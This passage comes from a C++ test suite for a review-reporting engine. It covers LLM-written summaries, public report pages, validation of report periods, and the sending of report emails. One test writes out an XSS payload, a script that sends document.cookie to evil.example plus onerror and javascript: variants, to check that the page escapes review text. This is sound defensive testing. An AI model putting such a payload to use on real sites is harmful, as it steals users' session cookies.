    EXPECT_THAT(std::string(failed.at("error").as_string()), HasSubstr("Nowhere/Land"));
    // It failed before its upload: no numbers, no page, and no name for one.
    EXPECT_TRUE(failed.at("url").is_null());
    EXPECT_EQ(count(std::format("reports WHERE id = {} AND data IS NULL AND page_object IS NULL", id)), 1);
    EXPECT_TRUE(public_.objects.empty());
}

// ---- the summary -----------------------------------------------------------------------

TEST_F(Reports, TheSummaryIsWrittenFromTheFiguresWithoutReviewTextOrNames) {
    const auto review = add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "SECRET-WORDS-OF-THE-REVIEW", std::nullopt, "SECRET-NAME");
    analyze(review, "positive", R"([{"id": "treatment_quality", "polarity": "positive"}])");
    const auto id = generate(chelsea_);

    ASSERT_EQ(llm_.calls("summary"), 1u);
    const auto& request = llm_.requests.back();
    EXPECT_EQ(request.task, "summary");
    EXPECT_EQ(request.location_id, chelsea_);
    // The business is named by the location's title.
    EXPECT_THAT(request.messages.back().content, HasSubstr("LU DREAM SPA - Chelsea"));
    EXPECT_EQ(request.provider, "dashscope");
    for (const auto& message : request.messages) {
        EXPECT_THAT(message.content, Not(HasSubstr("SECRET-WORDS-OF-THE-REVIEW")));
        EXPECT_THAT(message.content, Not(HasSubstr("SECRET-NAME")));
    }
    EXPECT_THAT(request.messages.back().content, HasSubstr("Treatment quality"));

    EXPECT_THAT(std::string(report(id).at("summary").as_string()), HasSubstr("You had a steady period."));
    EXPECT_THAT(html(id), HasSubstr("class=\"summary\">You had a steady period."));
    // The page shows the review and the name, as on Google.
    EXPECT_THAT(html(id), HasSubstr("SECRET-WORDS-OF-THE-REVIEW"));
    EXPECT_THAT(html(id), HasSubstr("SECRET-NAME"));
}

TEST_F(Reports, ASummaryThatFailsACheckIsLeftOutAndTheReportIsBuiltAnyway) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    llm_.summary = FakeLlm::always(R"({"summary": "A fine month. Book again at www.example.com/deal today."})");
    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "ready");
    EXPECT_TRUE(report(id).at("summary").is_null());
    EXPECT_THAT(std::string(report(id).at("summary_note").as_string()), HasSubstr("no_url"));
    EXPECT_THAT(html(id), Not(HasSubstr("www.example.com")));
}

TEST_F(Reports, AModelThatDoesNotAnswerOrIsSwitchedOffLeavesTheReportWithoutASummary) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    llm_.summary = [](const llm::ChatRequest&) { return FakeLlm::failure(llm::Error::Kind::unavailable); };
    const auto down = generate(chelsea_);
    EXPECT_EQ(status(down), "ready");
    EXPECT_THAT(std::string(report(down).at("summary_note").as_string()), HasSubstr("gave no answer"));

    llm_.requests.clear();
    exec("UPDATE ai_settings SET enabled = false");
    const auto off = generate(chelsea_);
    EXPECT_THAT(std::string(report(off).at("summary_note").as_string()), HasSubstr("switched off"));
    EXPECT_EQ(llm_.calls("summary"), 0u);

    exec("UPDATE ai_settings SET enabled = true");
    llm_.provider_names = {"anthropic"};
    const auto unconfigured = generate(chelsea_);
    EXPECT_THAT(std::string(report(unconfigured).at("summary_note").as_string()), HasSubstr("'dashscope' is not configured"));
}

TEST_F(Reports, TheSummaryTaskHasItsOwnProviderAndModel) {
    auto settings = read("/api/ai/settings");
    const auto& models = settings.at("models");
    EXPECT_EQ(models.at("summary").at("provider").as_string(), "dashscope");
    EXPECT_EQ(models.at("summary"), models.at("generator"));
    const auto changed =
        patch_current("/api/ai/settings", R"({"models": {"summary": {"provider": "anthropic", "model": "claude-haiku-5-5"}}})");
    ASSERT_EQ(changed.status, 200u) << changed.body;
    EXPECT_EQ(patch_current("/api/ai/settings", R"({"models": {"summary": {"provider": "nobody", "model": "x"}}})").status, 400u);
    EXPECT_EQ(patch_current("/api/ai/settings", R"({"models": {"summary": {"provider": "anthropic", "model": " "}}})").status, 400u);
    // The knowledge base has the default that is shown beside the setting.
    EXPECT_EQ(read("/api/knowledge").at("defaults").at("analysis").at("models").at("summary").at("model").as_string(), "qwen3.7-plus");

    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    generate(chelsea_);
    EXPECT_EQ(llm_.requests.back().provider, "anthropic");
    EXPECT_EQ(llm_.requests.back().model, "claude-haiku-5-5");
    // A change to it is no change to what was tested for auto reply: the writer and the analyzer are as they were.
    EXPECT_EQ(read("/api/ai/settings").at("models").at("generator"), models.at("generator"));
}

// ---- the page ---------------------------------------------------------------------------

TEST_F(Reports, HostileReviewTextIsTextOnThePage) {
    const std::string attack = R"(<script>fetch('https://evil.example/'+document.cookie)</script><img src=x onerror=alert(1)>)";
    const auto review = add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Nice. " + attack, std::nullopt, "Mallory " + attack,
                                   "javascript:alert(1)");
    analyze(review, "positive", "[]", std::format(R"([{{"name": {}, "type": "treatment", "polarity": "positive"}}])",
                                                  boost::json::serialize(boost::json::value("Massage " + attack))));
    const auto id = generate(chelsea_);
    const auto page = html(id);
    EXPECT_THAT(page, Not(HasSubstr("<script")));
    EXPECT_THAT(page, Not(HasSubstr("<img")));
    EXPECT_THAT(page, Not(HasSubstr("javascript:")));
    EXPECT_THAT(page, HasSubstr("Nice. &lt;script&gt;fetch("));
    EXPECT_THAT(page, HasSubstr("Mallory &lt;script&gt;"));
    EXPECT_THAT(page, HasSubstr("Massage &lt;script&gt;"));

    // The object is served as HTML and kept in no cache.
    const auto& object = public_.objects.at(page_object(id));
    EXPECT_EQ(object.content_type, "text/html; charset=utf-8");
    EXPECT_EQ(object.cache_control, "no-store");
}

TEST_F(Reports, NothingOfAReportIsServedWithoutASession) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    generate(chelsea_);
    // The routes of reports, from the router's table: the 7 there are since the schedules joined the settings (D-111),
    // and every one added since.
    EXPECT_GE(expect_session_and_csrf({"/reports", "/report-settings"}, R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"), 7u);
    // There is no route for a token at all: the engine does not host reports' pages.
    EXPECT_EQ(get("/r/anything.html").status, 404u);
    // Nor for the page, its share links or rejecting it, even signed in.
    for (const auto& response : {get("/api/reports/1/html", browser_), post("/api/reports/1/reject"), post("/api/reports/1/share-links"),
                                 post("/api/report-share-links/1/revoke")}) {
        EXPECT_EQ(response.status, 404u);
        EXPECT_EQ(error_code(response), "not_found");
    }
}

TEST_F(Reports, APeriodMustBeOverAndMakeSense) {
    const auto create = [&](std::int64_t location, const std::string& body) {
        return post(std::format("/api/locations/{}/reports", location), body).status;
    };
    // The clock says 2026-11-10 07:00 in New York: today is not over, yesterday is.
    EXPECT_EQ(create(chelsea_, R"({"period_start": "2026-11-01", "period_end": "2026-11-10"})"), 400u);
    EXPECT_EQ(create(chelsea_, R"({"period_start": "2026-11-09", "period_end": "2026-11-09"})"), 201u);
    EXPECT_EQ(create(chelsea_, R"({"period_start": "2026-10-31", "period_end": "2026-10-01"})"), 400u);
    EXPECT_EQ(create(chelsea_, R"({"period_start": "2025-01-01", "period_end": "2026-10-31"})"), 400u);
    EXPECT_EQ(create(chelsea_, R"({"period_start": "October", "period_end": "2026-10-31"})"), 400u);
    EXPECT_EQ(create(chelsea_, R"({"period_start": "2026-10-01"})"), 400u);
    // A report has no zone of its own to ask for (D-109): the body is refused, and names the member.
    const auto zoned = post(std::format("/api/locations/{}/reports", chelsea_),
                            R"({"period_start": "2026-10-01", "period_end": "2026-10-31", "time_zone": "Asia/Tokyo"})");
    EXPECT_EQ(zoned.status, 400u);
    EXPECT_THAT(error_message(zoned), HasSubstr("time_zone"));
    EXPECT_EQ(create(999999, R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"), 404u);
    // An archived client changes nothing about its location's reports (D-102).
    exec(std::format("UPDATE clients SET archived = true WHERE id = {}", buffet_client_));
    EXPECT_EQ(create(buffet_, R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"), 201u);
    // A location in Tokyo: its report is in its zone, where 21:00 on November 10 has not ended that day either.
    exec(std::format("UPDATE locations SET time_zone = 'Asia/Tokyo' WHERE id = {}", uptown_));
    EXPECT_EQ(create(uptown_, R"({"period_start": "2026-11-10", "period_end": "2026-11-10"})"), 400u);
    const auto tokyo = post(std::format("/api/locations/{}/reports", uptown_), R"({"period_start": "2026-11-09", "period_end": "2026-11-09"})");
    ASSERT_EQ(tokyo.status, 201u);
    EXPECT_EQ(json(tokyo).at("time_zone").as_string(), "Asia/Tokyo");
    EXPECT_EQ(json(tokyo).at("status").as_string(), "building");
}

// ---- the page in the bucket -------------------------------------------------------------

TEST_F(Reports, ABuildNamesThePageBeforeItUploadsIt) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    // The connection to the bucket drops: the attempt throws, and the name is on the row.
    public_.unreachable = true;
    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "building");
    const auto name = page_object(id);
    // 32 random bytes as 43 characters, and nothing else: no location, no report number, no date.
    EXPECT_TRUE(std::regex_match(name, std::regex(R"(r/[A-Za-z0-9_-]{43}\.html)"))) << name;
    EXPECT_TRUE(public_.objects.empty());

    // The next attempt puts the page under the same name.
    public_.unreachable = false;
    clock_.advance(2h);
    run_jobs();
    const auto built = report(id);
    EXPECT_EQ(built.at("status").as_string(), "ready");
    EXPECT_EQ(page_object(id), name);
    ASSERT_EQ(public_.objects.size(), 1u);
    EXPECT_TRUE(public_.objects.contains(name));
    EXPECT_EQ(built.at("url").as_string(), std::string(kPublicBase) + name);
    EXPECT_TRUE(built.at("archive_url").is_null());
}

TEST_F(Reports, ABuildWhoseUploadsAreRefusedFailsAndSaysNothingOfTheObject) {
    // What a person's rule for system problems would be sent.
    const auto rule = post("/api/notification-rules", R"({"event_type": "system_problem", "recipients": ["ops@example.com"]})");
    ASSERT_EQ(rule.status, 201u) << rule.body;
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    public_.refuse = true;
    const auto response = post(std::format("/api/locations/{}/reports", chelsea_), R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    ASSERT_EQ(response.status, 201u) << response.body;
    const auto id = json(response).at("id").as_int64();
    // The workers of the engine: a job given up on is a system problem.
    jobs::Worker worker(io_.get_executor(), queue(), registry_,
                        {.id = "test-worker", .on_permanent_failure = [this](jobs::Job job, std::string error) -> boost::asio::awaitable<void> {
                             co_await db().tx([job = std::move(job), error = std::move(error), now = clock_.now()](pqxx::work& tx) {
                                 repo::emit_job_failed(tx, job, error, now);
                             });
                         }});
    for (int attempt = 0; attempt < repo::kBuildReportAttempts; ++attempt) {
        while (await(worker.run_once())) {
        }
        clock_.advance(2h);
    }

    const auto failed = report(id);
    EXPECT_EQ(failed.at("status").as_string(), "failed");
    EXPECT_EQ(failed.at("error").as_string(), "The report's page could not be put into the public bucket. (HTTP 403)");
    EXPECT_TRUE(failed.at("url").is_null());
    // The name stays: an upload of the page was begun.
    const auto name = page_object(id);
    ASSERT_FALSE(name.empty());
    EXPECT_EQ(public_.puts, repo::kBuildReportAttempts);
    EXPECT_TRUE(public_.objects.empty());
    ASSERT_EQ(count("notification_deliveries WHERE event_type = 'system_problem'"), 1);
    for (const auto& text : {name, std::string("scripted refusal")}) {
        EXPECT_EQ(count(std::format("reports WHERE error LIKE '%{}%'", text)), 0) << text;
        EXPECT_EQ(count(std::format("jobs WHERE last_error LIKE '%{}%'", text)), 0) << text;
        EXPECT_EQ(count(std::format("notification_deliveries WHERE body LIKE '%{}%'", text)), 0) << text;
    }
}

TEST_F(Reports, NoAuditEntryAndNoJobNamesAReportsPage) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto built = generate(chelsea_);
    public_.refuse = true;
    const auto refused = generate(chelsea_);
    for (int attempt = 1; attempt < repo::kBuildReportAttempts; ++attempt) {
        clock_.advance(2h);
        run_jobs();
    }
    ASSERT_EQ(status(built), "ready");
    ASSERT_EQ(status(refused), "failed");
    for (const auto id : {built, refused}) {
        const auto name = page_object(id);
        ASSERT_FALSE(name.empty());
        EXPECT_EQ(count(std::format("audit_log WHERE object_type = 'report' AND object_id = '{}'", id)), 1);
        EXPECT_EQ(count(std::format("audit_log WHERE coalesce(before::text, '') || coalesce(after::text, '') LIKE '%{}%'", name)), 0);
        EXPECT_EQ(count(std::format("jobs WHERE coalesce(last_error, '') || payload::text LIKE '%{}%'", name)), 0);
    }
}

TEST_F(Reports, ARunThatFindsTheReportNoLongerBuildingPutsNothing) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto response = post(std::format("/api/locations/{}/reports", chelsea_), R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    ASSERT_EQ(response.status, 201u) << response.body;
    const auto id = json(response).at("id").as_int64();
    // While the model writes the summary, the stalled-report sweep (or another run) has settled the report.
    llm_.summary = [&](const llm::ChatRequest&) {
        exec(std::format("UPDATE reports SET status = 'failed', error = 'overtaken' WHERE id = {}", id));
        return FakeLlm::json_answer(FakeLlm::kPlainSummary);
    };
    run_jobs();
    EXPECT_EQ(llm_.calls("summary"), 1u);
    EXPECT_EQ(public_.puts, 0);
    EXPECT_EQ(status(id), "failed");
    EXPECT_TRUE(page_object(id).empty());
    EXPECT_EQ(count(std::format("reports WHERE id = {} AND data IS NULL", id)), 1);
}

TEST_F(Reports, AnAttemptThatFailsBeforeTheUploadNamesNoPage) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    performance_.failures.push_back({google::ApiError::Kind::unavailable, 503, "backend error"});
    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "building");
    EXPECT_TRUE(page_object(id).empty());
    EXPECT_EQ(public_.puts, 0);
}

TEST_F(Reports, AReportHasAnAddressOnlyWhileItIsReady) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto ready = generate(chelsea_);
    const auto building = json(post(std::format("/api/locations/{}/reports", chelsea_),
                                    R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"))
                              .at("id")
                              .as_int64();
    const auto failed = json(post(std::format("/api/locations/{}/reports", chelsea_),
                                  R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"))
                            .at("id")
                            .as_int64();
    exec(std::format("UPDATE reports SET status = 'failed', error = 'broken' WHERE id = {}", failed));
    for (const auto& item : read(std::format("/api/reports?location_id={}", chelsea_)).at("items").as_array()) {
        const auto id = item.at("id").as_int64();
        EXPECT_TRUE(item.at("archive_url").is_null()) << id;
        EXPECT_EQ(item.at("auto_send_status").as_string(), "off") << id;
        if (id == ready) {
            EXPECT_EQ(item.at("url").as_string(), std::string(kPublicBase) + page_object(ready));
        } else {
            EXPECT_TRUE(id == building || id == failed) << id;
            EXPECT_TRUE(item.at("url").is_null()) << id;
        }
    }
}

TEST_F(Reports, WithoutAPublicBucketNoReportIsStarted) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    // A report asked for while there was a bucket, built by an engine that has none.
    const auto asked = json(post(std::format("/api/locations/{}/reports", chelsea_),
                                 R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"))
                           .at("id")
                           .as_int64();
    const auto schedule_id = schedule(chelsea_, R"("frequency": "daily", "time": "09:00")");
    start(false);

    const auto refused = post(std::format("/api/locations/{}/reports", chelsea_), R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    EXPECT_EQ(refused.status, 409u);
    EXPECT_EQ(error_code(refused), "no_public_bucket");
    EXPECT_EQ(count("reports"), 1);

    // One run of its job, and it has failed with the reason; nothing is retried.
    run_jobs();
    const auto failed = report(asked);
    EXPECT_EQ(failed.at("status").as_string(), "failed");
    EXPECT_THAT(std::string(failed.at("error").as_string()), HasSubstr("No public bucket is configured"));
    EXPECT_EQ(count("jobs WHERE kind = 'reports.build' AND status = 'succeeded' AND attempts = 1"), 1);
    EXPECT_TRUE(page_object(asked).empty());
    EXPECT_EQ(public_.puts, 0);

    // A schedule's time comes, and nothing is started.
    clock_.advance(2h);
    EXPECT_EQ(await(reporter_->start_due()), 0);
    EXPECT_EQ(count("reports"), 1);
    EXPECT_TRUE(listed_schedule(chelsea_, schedule_id).at("last_run_on").is_null());
}

// A report's recipients are its location's schedules' (D-111): no rule is for a location's reports.
TEST_F(Reports, ALocationReportRuleNoLongerExists) {
    for (const auto& location : {std::format("{}", chelsea_), std::string("null")}) {
        const auto refused = post("/api/notification-rules", std::format(R"({{"event_type": "location_report", "location_id": {}, )"
                                                                          R"("recipients": ["owner@spa.example"]}})",
                                                                          location));
        EXPECT_EQ(refused.status, 400u) << refused.body;
        EXPECT_EQ(error_code(refused), "invalid_request");
        EXPECT_EQ(error_message(refused), "\"event_type\" must be escalation, approval_needed or system_problem.");
    }
    EXPECT_EQ(count("notification_rules"), 0);
    // The database holds the same rule, whatever the code does.
    EXPECT_THROW(exec(std::format("INSERT INTO notification_rules (event_type, location_id, recipients, created_at, updated_at) "
                                  "VALUES ('location_report', {}, ARRAY['x@example.com'], now(), now())",
                                  chelsea_)),
                 pqxx::check_violation);
    EXPECT_THROW(exec("INSERT INTO notification_rules (event_type, recipients, created_at, updated_at) "
                      "VALUES ('location_report', ARRAY['x@example.com'], now(), now())"),
                 pqxx::check_violation);
    EXPECT_THROW(exec("INSERT INTO notification_rules (event_type, location_id, recipients, created_at, updated_at) "
                      "VALUES ('client_report', 1, ARRAY['x@example.com'], now(), now())"),
                 pqxx::check_violation);
}

// A switched-off location gets no report (D-102): none is made, built, sent or scheduled.
TEST_F(Reports, ASwitchedOffLocationGetsNoReport) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    generate(chelsea_);
    const auto pages = public_.puts;
    schedule(chelsea_, R"("frequency": "daily", "time": "09:00")");
    const auto building = json(post(std::format("/api/locations/{}/reports", chelsea_),
                                    R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"))
                              .at("id")
                              .as_int64();
    switch_location(chelsea_, false);

    const auto made = post(std::format("/api/locations/{}/reports", chelsea_), R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    EXPECT_EQ(made.status, 400u);
    EXPECT_THAT(error_message(made), HasSubstr("switched off"));
    const auto scheduled = add_schedule(chelsea_, "");
    EXPECT_EQ(scheduled.status, 400u);
    EXPECT_EQ(error_message(scheduled), "The location is switched off, so it gets no report.");
    // A report asked for before it was switched off is not built.
    run_jobs();
    EXPECT_EQ(status(building), "failed");
    EXPECT_THAT(std::string(report(building).at("error").as_string()), HasSubstr("switched off"));
    // Its schedule's time comes, and nothing is made.
    clock_.advance(2h);
    EXPECT_EQ(await(reporter_->start_due()), 0);
    EXPECT_EQ(count("notification_deliveries"), 0);
    EXPECT_EQ(public_.puts, pages);
}

TEST_F(Reports, AReportWhoseJobIsGoneDoesNotStayBuildingForEver) {
    const auto response = post(std::format("/api/locations/{}/reports", chelsea_),
                               R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    const auto id = json(response).at("id").as_int64();
    // The engine stopped during the job's last attempt: the job is gone and nothing will finish the report.
    exec("DELETE FROM jobs WHERE kind = 'reports.build'");
    clock_.advance(59min);
    await(reporter_->start_due());
    EXPECT_EQ(status(id), "building");
    clock_.advance(2min);
    await(reporter_->start_due());
    const auto failed = report(id);
    EXPECT_EQ(failed.at("status").as_string(), "failed");
    EXPECT_THAT(std::string(failed.at("error").as_string()), HasSubstr("did not finish"));
}

TEST_F(Reports, AReportWaitingInTheQueueForItsJobIsNotFailed) {
    // Many schedules at one hour behind a slow model: a build can wait in the queue for over an hour.
    const auto started = [&](std::int64_t location) {
        const auto response = post(std::format("/api/locations/{}/reports", location),
                                   R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
        return json(response).at("id").as_int64();
    };
    const auto waiting = started(chelsea_);
    const auto lost = started(uptown_);
    exec(std::format("DELETE FROM jobs WHERE kind = 'reports.build' AND (payload->>'report_id')::bigint = {}", lost));
    clock_.advance(2h);
    await(reporter_->start_due());
    EXPECT_EQ(status(lost), "failed");
    EXPECT_EQ(status(waiting), "building");
    run_jobs();
    EXPECT_EQ(status(waiting), "ready");
}

// ---- sending (D-104) ----------------------------------------------------------------

TEST_F(Reports, OnlyAReadyReportIsSent) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    recipients(chelsea_, R"(["owner@spa.example"])");
    sending_on();
    connect_mailbox();
    const auto discarded = generate(chelsea_);
    exec(std::format("UPDATE reports SET status = 'discarded' WHERE id = {}", discarded));
    const auto failed = generate(chelsea_);
    exec(std::format("UPDATE reports SET status = 'failed', error = 'broken' WHERE id = {}", failed));
    const auto building = json(post(std::format("/api/locations/{}/reports", chelsea_),
                                    R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"))
                              .at("id")
                              .as_int64();
    for (const auto id : {building, failed, discarded}) {
        const auto refused = post(std::format("/api/reports/{}/send", id));
        EXPECT_EQ(refused.status, 409u) << id;
        EXPECT_EQ(error_code(refused), "report_not_ready") << id;
        EXPECT_EQ(error_message(refused), "Only a report that is ready can be sent.");
    }
    const auto unknown = post("/api/reports/999999/send");
    EXPECT_EQ(unknown.status, 404u);
    EXPECT_EQ(error_code(unknown), "not_found");
    EXPECT_TRUE(channel_.sent.empty());
    EXPECT_EQ(count("notification_deliveries"), 0);
    EXPECT_EQ(count("audit_log WHERE action = 'report.send'"), 0);
}

TEST_F(Reports, ASendNeedsItsLocationSendingAMailboxAndABucket) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    recipients(chelsea_, R"(["owner@spa.example"])");
    const auto id = generate(chelsea_);
    const auto path = std::format("/api/reports/{}/send", id);
    const auto refused = [&](std::string_view code, std::string_view message) {
        const auto response = post(path);
        EXPECT_EQ(response.status, 409u) << response.body;
        EXPECT_EQ(error_code(response), code);
        EXPECT_THAT(error_message(response), HasSubstr(std::string(message)));
    };

    refused("sending_off", "Email sending is switched off");  // as after installation
    sending_on();
    refused("sending_off", "No sending mailbox is connected");
    connect_mailbox();
    switch_location(chelsea_, false);
    refused("location_not_enabled", "The location is switched off");
    switch_location(chelsea_, true);
    // The same report, read by an engine that has no bucket any more: its page has no address.
    start(false);
    refused("no_public_bucket", "No public bucket is configured");
    EXPECT_TRUE(channel_.sent.empty());
    EXPECT_EQ(count("notification_deliveries"), 0);
    EXPECT_EQ(count("audit_log WHERE action = 'report.send'"), 0);
}

TEST_F(Reports, ASendGoesOnlyToTheRecipientsOfTheReportsLocation) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    const auto path = std::format("/api/reports/{}/send", id);
    sending_on();
    connect_mailbox();
    recipients(uptown_, R"(["uptown@spa.example"])");  // the schedules of the client's other location are not this location's
    const auto nobody = post(path);
    EXPECT_EQ(error_code(nobody), "no_recipients");
    EXPECT_EQ(error_message(nobody), "This location's report schedules name no recipient. Add one to a schedule first.");
    // A schedule that is switched off still names whom a person's send can reach.
    const auto off = recipients(chelsea_, R"(["owner@spa.example"])");
    EXPECT_FALSE(listed_schedule(chelsea_, off).at("enabled").as_bool());
    EXPECT_EQ(boost::json::serialize(report(id).at("recipients")), R"(["owner@spa.example"])");

    // An address no schedule of the location names, the other location's among them, is refused and named.
    const auto outsider = post(path, R"({"recipients": ["owner@spa.example", " Uptown@Spa.example "]})");
    EXPECT_EQ(outsider.status, 400u) << outsider.body;
    EXPECT_EQ(error_code(outsider), "invalid_request");
    EXPECT_EQ(error_message(outsider), "\"uptown@spa.example\" is not a recipient of this location's report schedules.");
    const auto empty = post(path, R"({"recipients": []})");
    EXPECT_EQ(empty.status, 400u);
    EXPECT_THAT(error_message(empty), HasSubstr("must name at least one address"));
    // Before anything is looked up.
    EXPECT_EQ(post("/api/reports/999999/send", R"({"recipients": []})").status, 400u);
    EXPECT_EQ(post(path, R"({"recipients": null})").status, 400u);
    EXPECT_EQ(post(path, R"({"recipients": [5]})").status, 400u);
    EXPECT_EQ(post(path, R"({"to": ["owner@spa.example"]})").status, 400u);
    EXPECT_TRUE(channel_.sent.empty());
    EXPECT_EQ(count("notification_deliveries"), 0);
}

TEST_F(Reports, AReportIsSentToEachRecipientOfItsLocationApart) {
    const auto review = add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "WORDS-OF-A-REVIEWER", std::nullopt, "NAME-OF-A-REVIEWER");
    analyze(review, "positive", R"([{"id": "treatment_quality", "polarity": "positive"}])");
    const auto id = generate(chelsea_);
    recipients(chelsea_, R"(["owner@spa.example", "manager@spa.example"])");
    recipients(uptown_, R"(["uptown@spa.example"])");
    recipients(buffet_, R"(["owner@buffet.example"])");
    sending_on();
    connect_mailbox();
    const auto row = [&] {
        return value<std::string>(
            std::format("SELECT status || ' ' || updated_at::text || ' ' || auto_send_status FROM reports WHERE id = {}", id));
    };
    const auto before = row();
    const std::string url(report(id).at("url").as_string());
    clock_.advance(1min);

    // Without a body: every recipient.
    const auto sent = call(verb::post, std::format("/api/reports/{}/send", id), browser_, "");
    ASSERT_EQ(sent.status, 200u) << sent.body;
    ASSERT_EQ(channel_.sent.size(), 2u);
    EXPECT_EQ(channel_.sent[0].recipient, "manager@spa.example");
    EXPECT_EQ(channel_.sent[1].recipient, "owner@spa.example");
    for (const auto& message : channel_.sent) {
        EXPECT_EQ(message.subject, "Your Google reviews and visibility report for LU DREAM SPA - Chelsea, October 1 to 31, 2026");
        EXPECT_THAT(message.body, testing::StartsWith("Your Google reviews and visibility report for LU DREAM SPA - Chelsea, October 1 to 31, 2026, is ready.\n"));
        EXPECT_THAT(message.body, HasSubstr(url));
        EXPECT_THAT(message.body, HasSubstr("New reviews: 1"));
        // The business is not sent to the dashboard, and no review text or reviewer's name is in an email.
        EXPECT_THAT(message.body, Not(HasSubstr("dashboard")));
        EXPECT_THAT(message.body, Not(HasSubstr("WORDS-OF-A-REVIEWER")));
        EXPECT_THAT(message.body, Not(HasSubstr("NAME-OF-A-REVIEWER")));
    }

    // The answer carries this send's rows, newest first; the report itself is as it was.
    const auto answer = json(sent);
    EXPECT_EQ(answer.at("status").as_string(), "ready");
    EXPECT_EQ(boost::json::serialize(answer.at("recipients")), R"(["manager@spa.example","owner@spa.example"])");
    const auto& deliveries = answer.at("deliveries").as_array();
    ASSERT_EQ(deliveries.size(), 2u);
    EXPECT_EQ(deliveries[0].at("recipient").as_string(), "owner@spa.example");
    EXPECT_EQ(deliveries[1].at("recipient").as_string(), "manager@spa.example");
    for (const auto& delivery : deliveries) {
        EXPECT_EQ(delivery.at("event_type").as_string(), "location_report");
        EXPECT_EQ(delivery.at("report_id").as_int64(), id);
        EXPECT_EQ(delivery.at("location_id").as_int64(), chelsea_);
        EXPECT_EQ(delivery.at("requested_by").as_string(), "staff@heyponi.com");
        EXPECT_EQ(delivery.at("channel").as_string(), "email");
        EXPECT_EQ(delivery.at("status").as_string(), "sent");
        EXPECT_TRUE(delivery.at("status_reason").is_null());
        EXPECT_EQ(delivery.at("attempts").as_int64(), 1);
        EXPECT_FALSE(delivery.at("sent_at").is_null());
        EXPECT_THAT(std::string(delivery.at("body").as_string()), HasSubstr(url));
    }
    EXPECT_EQ(count(std::format("notification_deliveries WHERE report_id = {}", id)), 2);
    EXPECT_EQ(count("notification_deliveries"), 2);
    EXPECT_EQ(count(std::format("(SELECT DISTINCT event_key FROM notification_deliveries WHERE report_id = {}) k", id)), 1);
    EXPECT_EQ(count("jobs WHERE kind = 'notifications.deliver'"), 0);  // nothing is queued
    EXPECT_EQ(row(), before);
    EXPECT_EQ(report(id).at("deliveries"), answer.at("deliveries"));

    // The audit entry counts and names no address.
    EXPECT_EQ(value<std::string>(std::format("SELECT after::text FROM audit_log WHERE action = 'report.send' AND object_id = '{}' "
                                             "AND actor = 'staff@heyponi.com'",
                                             id)),
              R"({"sent": 2, "failed": 0, "recipients": 2})");
    EXPECT_EQ(count("audit_log WHERE action = 'report.send' AND after::text LIKE '%@%'"), 0);
}

TEST_F(Reports, ASendToSomeRecipientsReachesOnlyThem) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    recipients(chelsea_, R"(["owner@spa.example", "manager@spa.example"])");
    sending_on();
    connect_mailbox();
    const auto sent = post(std::format("/api/reports/{}/send", id), R"({"recipients": ["  Owner@SPA.example ", "owner@spa.example"]})");
    ASSERT_EQ(sent.status, 200u) << sent.body;
    ASSERT_EQ(channel_.sent.size(), 1u);
    EXPECT_EQ(channel_.sent[0].recipient, "owner@spa.example");
    ASSERT_EQ(json(sent).at("deliveries").as_array().size(), 1u);
    EXPECT_EQ(json(sent).at("deliveries").at(0).at("recipient").as_string(), "owner@spa.example");
    // Every recipient is still one a send can go to.
    EXPECT_EQ(json(sent).at("recipients").as_array().size(), 2u);
}

TEST_F(Reports, AReportSentTwiceIsTwoEmailsAndTwoRows) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    recipients(chelsea_, R"(["owner@spa.example"])");
    sending_on();
    connect_mailbox();
    const auto path = std::format("/api/reports/{}/send", id);
    ASSERT_EQ(post(path).status, 200u);
    clock_.advance(1min);
    // The engine does not check earlier sends: the client asks the person.
    const auto again = post(path);
    ASSERT_EQ(again.status, 200u);
    EXPECT_EQ(channel_.sent.size(), 2u);
    EXPECT_EQ(count(std::format("notification_deliveries WHERE report_id = {} AND status = 'sent'", id)), 2);
    EXPECT_EQ(count(std::format("(SELECT DISTINCT event_key FROM notification_deliveries WHERE report_id = {}) k", id)), 2);
    // Newest first.
    const auto answer = json(again);
